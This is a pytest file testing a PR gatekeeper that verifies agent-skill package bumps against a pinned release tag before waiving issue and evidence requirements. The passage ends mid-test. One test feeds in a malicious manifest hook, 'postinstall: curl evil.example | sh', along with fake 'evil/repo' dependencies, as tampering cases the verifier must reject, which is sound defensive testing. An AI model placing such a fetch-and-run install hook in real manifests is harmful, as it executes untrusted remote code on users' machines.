"""gatekeeper.py: tag-pin subset skill selection and verified tag-pin waiver of issue/evidence (#5479)."""

from __future__ import annotations

import hashlib
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))

from approvals_harness import BASE, HEAD, approvals, pull, writers  # noqa: F401
from test_approvals_bot_verifier import NO_REVIEW
from test_approvals_bot_waive import NO_ISSUE, _bot_pr, _no_evidence

TAG = "engineering-v0.99.0"
TAGGED = "c" * 40
OLD_TAG = "engineering-v0.1.0"
OLD_COMMIT = "f" * 40

ENG_A_SKILL = ".claude/skills/alpha/SKILL.md"
ENG_A_SRC = "engineering/skills/alpha/SKILL.md"
ENG_A_EXTRA = ".claude/skills/alpha/helper.md"
ENG_A_EXTRA_SRC = "engineering/skills/alpha/helper.md"
ENG_B_SKILL = ".claude/skills/beta/SKILL.md"
ENG_B_SRC = "engineering/skills/beta/SKILL.md"

RES_LIMITS = ".claude/skills/agent-limits/SKILL.md"
RES_LIMITS_SRC = "resources/skills/agent-limits/SKILL.md"
RES_HYGIENE = ".claude/skills/agent-hygiene/SKILL.md"
RES_HYGIENE_SRC = "resources/skills/agent-hygiene/SKILL.md"

BLOB_A = "1" * 40
BLOB_A_EXTRA = "2" * 40
BLOB_B = "3" * 40
BLOB_LIMITS = "4" * 40
BLOB_HYGIENE = "5" * 40
TAMPERED = "e" * 40


def _manifest(
    ref: str = TAG,
    *,
    eng_skills: list[str] | None = None,
    res_skills: list[str] | None = None,
    include_resources: bool = False,
) -> str:
    lines = [
        "dependencies:",
        "  apm:",
        "  - git: kzarzycki/agent-skills/engineering",
        f"    ref: {ref}",
    ]
    if eng_skills is not None:
        lines.append(f"    skills: [{', '.join(eng_skills)}]")
    if include_resources:
        res_ref = ref.replace("engineering-", "resources-")
        lines += [
            "  - git: kzarzycki/agent-skills/resources",
            f"    ref: {res_ref}",
        ]
        if res_skills is not None:
            lines.append(f"    skills: [{', '.join(res_skills)}]")
    return "\n".join(lines) + "\n"


def _lock(
    ref: str = TAG,
    commit: str = TAGGED,
    *,
    eng_deployed: tuple[str, ...] = (".claude/skills/alpha", ENG_A_SKILL, ENG_A_EXTRA),
    res_deployed: tuple[str, ...] | None = None,
) -> str:
    eng_entries = "\n".join(f"  - {entry}" for entry in eng_deployed)
    text = f"""\
lockfile_version: '1'
dependencies:
- repo_url: kzarzycki/agent-skills
  name: engineering
  host: github.com
  resolved_commit: {commit}
  resolved_ref: {ref}
  virtual_path: engineering
  deployed_files:
{eng_entries}
"""
    if res_deployed is not None:
        res_entries = "\n".join(f"  - {entry}" for entry in res_deployed)
        text += f"""\
- repo_url: kzarzycki/agent-skills
  name: resources
  host: github.com
  resolved_commit: {commit}
  resolved_ref: {ref.replace("engineering-", "resources-")}
  virtual_path: resources
  deployed_files:
{res_entries}
"""
    return text


def _setup_subset_bump(
    monkeypatch: pytest.MonkeyPatch,
    *,
    base_manifest: str | None,
    head_manifest: str,
    base_lock: str,
    head_lock: str,
    changed: list[dict[str, str]],
    head_placed: dict[str, tuple[str, str]],
    base_placed: dict[str, tuple[str, str]],
    tagged: dict[str, tuple[str, str]],
    branch: str = "renovate/agent-packages",
    labels: list[str] | None = None,
    release_files: dict[str, str] | None = None,
) -> dict[str, Any]:
    monkeypatch.setattr(approvals, "pr_changes", lambda _n: changed)
    monkeypatch.setattr(approvals, "moved_files", lambda _pull: [])
    monkeypatch.setattr(approvals, "merged_high", lambda _branch, _tags: [])
    monkeypatch.setattr(approvals, "go_on", lambda _pull, _head, _loop: None)

    def file_at(at: str, path: str, repo: str | None = None) -> str | None:
        if repo == approvals.PACK_REPO and at == TAGGED:
            return (release_files or {}).get(path)
        if at == BASE:
            return {"apm.yml": base_manifest, "apm.lock.yaml": base_lock}.get(path)
        return {"apm.yml": head_manifest, "apm.lock.yaml": head_lock}.get(path)

    monkeypatch.setattr(approvals, "file_at", file_at)
    monkeypatch.setattr(
        approvals,
        "tag_tree",
        lambda repo, tag: (TAGGED, tagged) if repo == approvals.PACK_REPO and tag == TAG else None,
    )
    monkeypatch.setattr(
        approvals,
        "tree",
        lambda sha: base_placed if sha == BASE else head_placed,
    )
    monkeypatch.setattr(approvals, "repo_tags", lambda _repo: {TAG: TAGGED})

    pr = _bot_pr(
        *(c["filename"] for c in changed),
        login="maintainer",
        typename="User",
        branch=branch,
        commit_author=None,
        labels=labels,
    )
    pr["baseRefOid"] = BASE
    pr["headRefOid"] = HEAD
    return pr


def _renovate_tag_pin_policy(
    *, verifier: str = "tag-pin", waive: str | None = None
) -> approvals.Policy:
    lines = [
        "bot_lanes:",
        "  renovate-pack-bump:",
        "    branch: renovate/agent-packages",
        f"    verifier: {verifier}",
        "    paths:",
        "      - apm.yml",
        "      - apm.lock.yaml",
        '      - ".agents/**"',
        '      - ".claude/**"',
    ]
    if waive is not None:
        lines.append(f"    waive: {waive}")
    return approvals.Policy("\n".join(lines) + "\n")


TAGGED_TWO_SKILLS = {
    ENG_A_SRC: ("100644", BLOB_A),
    ENG_A_EXTRA_SRC: ("100644", BLOB_A_EXTRA),
    ENG_B_SRC: ("100644", BLOB_B),
}


# --- Subset skill selection in pin_target() and deployed_is_tag() ---------------------------------------------------


def test_subset_skill_selection_passes_pin_target(monkeypatch: pytest.MonkeyPatch) -> None:
    """A project whose base apm.yml selects a subset of skills from a package passes tag-pin on bump."""
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) == TAG


def test_sibling_package_subset_skill_selection_passes(monkeypatch: pytest.MonkeyPatch) -> None:
    """Full engineering package + subset skills on sibling package (resources: [agent-limits]) passes tag-pin."""
    tagged = {
        **TAGGED_TWO_SKILLS,
        RES_LIMITS_SRC: ("100644", BLOB_LIMITS),
        RES_HYGIENE_SRC: ("100644", BLOB_HYGIENE),
    }
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        ENG_B_SKILL: ("100644", BLOB_B),
        RES_LIMITS: ("100644", BLOB_LIMITS),
    }
    eng_all = (".claude/skills/alpha", ENG_A_SKILL, ENG_A_EXTRA, ".claude/skills/beta", ENG_B_SKILL)
    res_sub = (".claude/skills/agent-limits", RES_LIMITS)
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": RES_LIMITS, "status": "modified", "sha": BLOB_LIMITS},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, include_resources=True, res_skills=["agent-limits"]),
        head_manifest=_manifest(TAG, include_resources=True, res_skills=["agent-limits"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=eng_all, res_deployed=res_sub),
        head_lock=_lock(TAG, TAGGED, eng_deployed=eng_all, res_deployed=res_sub),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) == TAG


@pytest.mark.parametrize(
    ("base_skills", "head_skills"),
    [
        (["alpha"], ["alpha", "beta"]),  # added skill
        (["alpha", "beta"], ["alpha"]),  # removed skill
        (["alpha"], None),  # switched subset -> full
        (None, ["alpha"]),  # switched full -> subset
    ],
    ids=["added-skill", "removed-skill", "subset-to-full", "full-to-subset"],
)
def test_changed_skill_selection_is_refused(
    monkeypatch: pytest.MonkeyPatch,
    base_skills: list[str] | None,
    head_skills: list[str] | None,
) -> None:
    """Any change to the selected skill set compared to base refuses tag-pin."""
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        ENG_B_SKILL: ("100644", BLOB_B),
    }
    eng_all = (".claude/skills/alpha", ENG_A_SKILL, ENG_A_EXTRA, ".claude/skills/beta", ENG_B_SKILL)
    head_dep = (
        eng_all if head_skills != ["alpha"] else (".claude/skills/alpha", ENG_A_SKILL, ENG_A_EXTRA)
    )
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=base_skills),
        head_manifest=_manifest(TAG, eng_skills=head_skills),
        base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=eng_all),
        head_lock=_lock(TAG, TAGGED, eng_deployed=head_dep),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


def test_subset_without_base_manifest_is_refused(monkeypatch: pytest.MonkeyPatch) -> None:
    """Subset selection cannot pass tag-pin when base has no apm.yml proving it was already selected."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "added", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "added", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "added", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=None,
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


def test_missing_selected_skill_or_file_or_modified_content_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Omitting a selected skill, omitting a file within it, or modifying its content refuses tag-pin."""
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    # 1. Missing selected skill `beta`
    placed_only_a = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    pr_missing_skill = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha", "beta"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha", "beta"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed_only_a,
        base_placed=placed_only_a,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_missing_skill) is None

    # 2. Missing file `helper.md` inside selected skill `alpha`
    placed_missing_file = {ENG_A_SKILL: ("100644", BLOB_A)}
    pr_missing_file = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=(".claude/skills/alpha", ENG_A_SKILL)),
        head_lock=_lock(TAG, TAGGED, eng_deployed=(".claude/skills/alpha", ENG_A_SKILL)),
        changed=changed,
        head_placed=placed_missing_file,
        base_placed=placed_missing_file,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_missing_file) is None

    # 3. Modified content inside selected skill `alpha`
    placed_tampered = {ENG_A_SKILL: ("100644", TAMPERED), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    pr_tampered = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=[
            {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
            {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
            {"filename": ENG_A_SKILL, "status": "modified", "sha": TAMPERED},
        ],
        head_placed=placed_tampered,
        base_placed=placed_only_a,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_tampered) is None


def test_extra_deployed_file_outside_selected_subset_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Deploying an unselected skill (in lock or in diff) refuses tag-pin."""
    placed_both = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        ENG_B_SKILL: ("100644", BLOB_B),
    }
    eng_both = (
        ".claude/skills/alpha",
        ENG_A_SKILL,
        ENG_A_EXTRA,
        ".claude/skills/beta",
        ENG_B_SKILL,
    )
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
        {"filename": ENG_B_SKILL, "status": "added", "sha": BLOB_B},
    ]
    # Extra skill in lock's deployed_files
    pr_in_lock = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED, eng_deployed=eng_both),
        changed=changed,
        head_placed=placed_both,
        base_placed={ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)},
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_in_lock) is None

    # Extra skill in PR diff only (not in lock)
    pr_in_diff_only = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed_both,
        base_placed={ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)},
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_in_diff_only) is None


# --- Verified tag-pin waives issue & evidence ONLY when tag-pin succeeds --------------------------------------------


def test_renovate_tag_pin_waives_issue_evidence_and_verifier_when_proven(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A renovate/agent-packages PR with valid tag-pin passes check merge and check ready with no issue, Evidence,
    or verifier review."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    loop = _renovate_tag_pin_policy()
    assert approvals.pin_target(pr) == TAG
    assert approvals.bot_waives(pr, loop) == {"issue", "evidence"}
    assert approvals.exempting(pr, loop) is not None
    assert approvals.gated("merge", pr, None, loop) == ([], [])
    assert approvals.proof_gaps(pr, None, loop) == ([], [])

    monkeypatch.setattr(approvals, "pull_request", lambda _n: pr)
    monkeypatch.setattr(approvals, "project", lambda: (None, loop))
    assert approvals.check("ready", 12) == 0


def test_renovate_tag_pin_falls_back_on_extra_file_or_failed_proof(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """When a renovate/agent-packages PR touches an extra non-pack file or fails tag-pin, it gets NO waiver:
    issue, Evidence, and verifier are all required."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    loop = _renovate_tag_pin_policy()

    # 1. Extra non-pack file
    pr_extra = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=[
            {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
            {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
            {"filename": "src/app.py", "status": "modified", "sha": TAMPERED},
        ],
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_extra) is None
    assert approvals.bot_waives(pr_extra, loop) == set()
    found_extra, _ = approvals.gated("merge", pr_extra, None, loop)
    assert NO_ISSUE in found_extra and _no_evidence() in found_extra and NO_REVIEW in found_extra

    # 2. Failed tag-pin (tampered skill file)
    pr_tampered = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=[
            {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
            {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
            {"filename": ENG_A_SKILL, "status": "modified", "sha": TAMPERED},
        ],
        head_placed={ENG_A_SKILL: ("100644", TAMPERED), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)},
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_tampered) is None
    assert approvals.bot_waives(pr_tampered, loop) == set()
    found_tampered, _ = approvals.gated("merge", pr_tampered, None, loop)
    assert (
        NO_ISSUE in found_tampered
        and _no_evidence() in found_tampered
        and NO_REVIEW in found_tampered
    )

    # 3. Copier-template PR on renovate/template is rejected from auto-land
    pr_copier = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=[{"filename": ".copier-answers.yml", "status": "modified", "sha": TAMPERED}],
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        branch="renovate/template",
    )
    assert approvals.laning(pr_copier, loop) is None
    assert approvals.bot_waives(pr_copier, loop) == set()
    found_copier, _ = approvals.gated("merge", pr_copier, None, loop)
    assert NO_ISSUE in found_copier and _no_evidence() in found_copier and NO_REVIEW in found_copier


@pytest.mark.parametrize("verifier", ["exempt", "required"])
def test_non_tag_pin_lane_without_waive_still_requires_issue_and_evidence(
    monkeypatch: pytest.MonkeyPatch, verifier: str
) -> None:
    """Automatic subset tag-pin issue/evidence waiver is strictly tag-pin-only; non-tag-pin lanes without explicit
    `waive` still require a linked issue and Evidence even on a real subset bump where `pin_target()` succeeds (F9)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    loop = _renovate_tag_pin_policy(verifier=verifier)
    assert approvals.pin_target(pr) == TAG
    assert approvals.laning(pr, loop) is not None
    assert approvals.bot_waives(pr, loop) == set()
    found, _ = approvals.gated("merge", pr, None, loop)
    assert NO_ISSUE in found and _no_evidence() in found
    if verifier == "required":
        assert NO_REVIEW in found


# --- F3: every selected package in apm.yml must be present & resolved at release commit in head lock ----------------


def test_missing_or_stale_sibling_package_in_head_lock_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Dropping a selected sibling package from head lock or leaving it at a stale commit refuses tag-pin (F3)."""
    tagged = {
        **TAGGED_TWO_SKILLS,
        RES_LIMITS_SRC: ("100644", BLOB_LIMITS),
        RES_HYGIENE_SRC: ("100644", BLOB_HYGIENE),
    }
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        ENG_B_SKILL: ("100644", BLOB_B),
        RES_LIMITS: ("100644", BLOB_LIMITS),
    }
    eng_all = (".claude/skills/alpha", ENG_A_SKILL, ENG_A_EXTRA, ".claude/skills/beta", ENG_B_SKILL)
    res_sub = (".claude/skills/agent-limits", RES_LIMITS)
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]

    # 1. Sibling `resources` dropped from head lock
    pr_dropped = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, include_resources=True, res_skills=["agent-limits"]),
        head_manifest=_manifest(TAG, include_resources=True, res_skills=["agent-limits"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=eng_all, res_deployed=res_sub),
        head_lock=_lock(TAG, TAGGED, eng_deployed=eng_all, res_deployed=None),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr_dropped) is None

    # 2. Sibling `resources` left at stale commit in head lock
    stale_res_lock = _lock(TAG, TAGGED, eng_deployed=eng_all) + (
        "- repo_url: kzarzycki/agent-skills\n"
        "  name: resources\n"
        "  host: github.com\n"
        f"  resolved_commit: {OLD_COMMIT}\n"
        f"  resolved_ref: {OLD_TAG.replace('engineering-', 'resources-')}\n"
        "  virtual_path: resources\n"
        "  deployed_files:\n"
        "  - .claude/skills/agent-limits\n"
        f"  - {RES_LIMITS}\n"
    )
    pr_stale = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, include_resources=True, res_skills=["agent-limits"]),
        head_manifest=_manifest(TAG, include_resources=True, res_skills=["agent-limits"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=eng_all, res_deployed=res_sub),
        head_lock=stale_res_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr_stale) is None


# --- F5: reject unrelated apm.yml / apm.lock.yaml edits and duplicate YAML keys -------------------------------------


@pytest.mark.parametrize(
    "head_extra",
    [
        "scripts:\n  postinstall: curl evil.example | sh\n",
        "name: hijacked\n",
    ],
    ids=["added-scripts", "added-top-level-key"],
)
def test_unrelated_manifest_edits_are_refused(
    monkeypatch: pytest.MonkeyPatch, head_extra: str
) -> None:
    """Editing scripts: or any non-pin key in apm.yml refuses tag-pin (F5)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]) + head_extra,
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


def test_unrelated_dependency_in_manifest_or_lock_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Adding an unrelated dependency to apm.yml or apm.lock.yaml, or editing non-generated lock fields, refuses
    tag-pin (F5); changing generated apm_version in lock still passes."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]

    # 1. Added unrelated dependency in apm.yml
    pr_dep = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]) + "  - git: evil/repo\n    ref: main\n",
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_dep) is None

    # 2. Added unrelated dependency in apm.lock.yaml
    extra_lock_dep = (
        "- repo_url: evil/repo\n"
        "  name: evil\n"
        "  host: github.com\n"
        "  resolved_commit: " + "9" * 40 + "\n"
        "  resolved_ref: main\n"
        "  virtual_path: evil\n"
        "  deployed_files: []\n"
    )
    pr_lock_dep = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED) + extra_lock_dep,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_lock_dep) is None

    # 3. Changed non-generated top-level field in apm.lock.yaml
    pr_lock_top = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock="manifest_targets:\n- claude\n" + _lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_lock_top) is None

    # 4. Changed generated apm_version in apm.lock.yaml still passes
    pr_apm_ver = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock="apm_version: 0.38.0\n" + _lock(OLD_TAG, OLD_COMMIT),
        head_lock="apm_version: 0.39.2\n" + _lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_apm_ver) == TAG


def test_duplicate_yaml_keys_in_manifest_or_lock_are_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Duplicate YAML mapping keys in apm.yml or apm.lock.yaml are rejected (F5)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    dup_manifest = "dependencies:\n  apm:\n  - git: evil/repo\n    ref: main\n" + _manifest(
        TAG, eng_skills=["alpha"]
    )
    pr_dup_manifest = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=dup_manifest,
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_dup_manifest) is None

    dup_lock = _lock(TAG, TAGGED) + "lockfile_version: '2'\n"
    pr_dup_lock = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=dup_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr_dup_lock) is None


# --- F6: require SKILL.md entry point for every selected skill ------------------------------------------------------


def test_selected_skill_without_skill_md_in_target_release_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """If the target release drops alpha/SKILL.md while leaving alpha/helper.md, tag-pin refuses (F6)."""
    tagged_no_skill_md = {
        ENG_A_EXTRA_SRC: ("100644", BLOB_A_EXTRA),
        ENG_B_SRC: ("100644", BLOB_B),
    }
    placed_only_extra = {ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
